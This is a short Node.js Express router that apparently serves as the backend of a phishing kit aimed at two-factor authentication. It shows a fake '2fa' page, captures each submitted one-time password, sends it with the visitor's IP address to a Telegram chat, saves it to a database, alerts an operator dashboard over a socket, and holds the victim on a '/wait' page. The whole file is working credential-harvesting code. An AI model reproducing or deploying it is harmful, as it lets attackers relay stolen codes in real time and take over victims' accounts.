var express = require('express');
var router = express.Router();
var path = require('path');
const database = require('../database/')
const { io } = require("socket.io-client");
const socket = io('http://localhost:3000', {
      query: { isAdmin: true }
});
const sendTelegram = require('./sendMess.js')
require('dotenv').config({ path: path.join(__dirname, '.env') });

router.get('/:param', async (req, res, next) =>{
    res.render('2fa', { _id: req.params.param, alert: await database["users.js"].findOne({_id: req.params.param})});
});

router.post('/:param', async (req, res, next) =>{
    // console.log(req.body)
    await sendTelegram(`OTP : ${req.body.otp}\nFrom IP Address: ${req.headers['x-real-ip']}`, process.env.CHAT_ID)
    let save = await database["users.js"].findOneAndUpdate({ipAddress: req.headers['x-real-ip'], _id: req.params.param}, {lastMess: req.body.otp}, {new : true})
    socket.emit("reload", save)
    res.redirect(`/wait/${req.params.param}`)
});

module.exports = router;
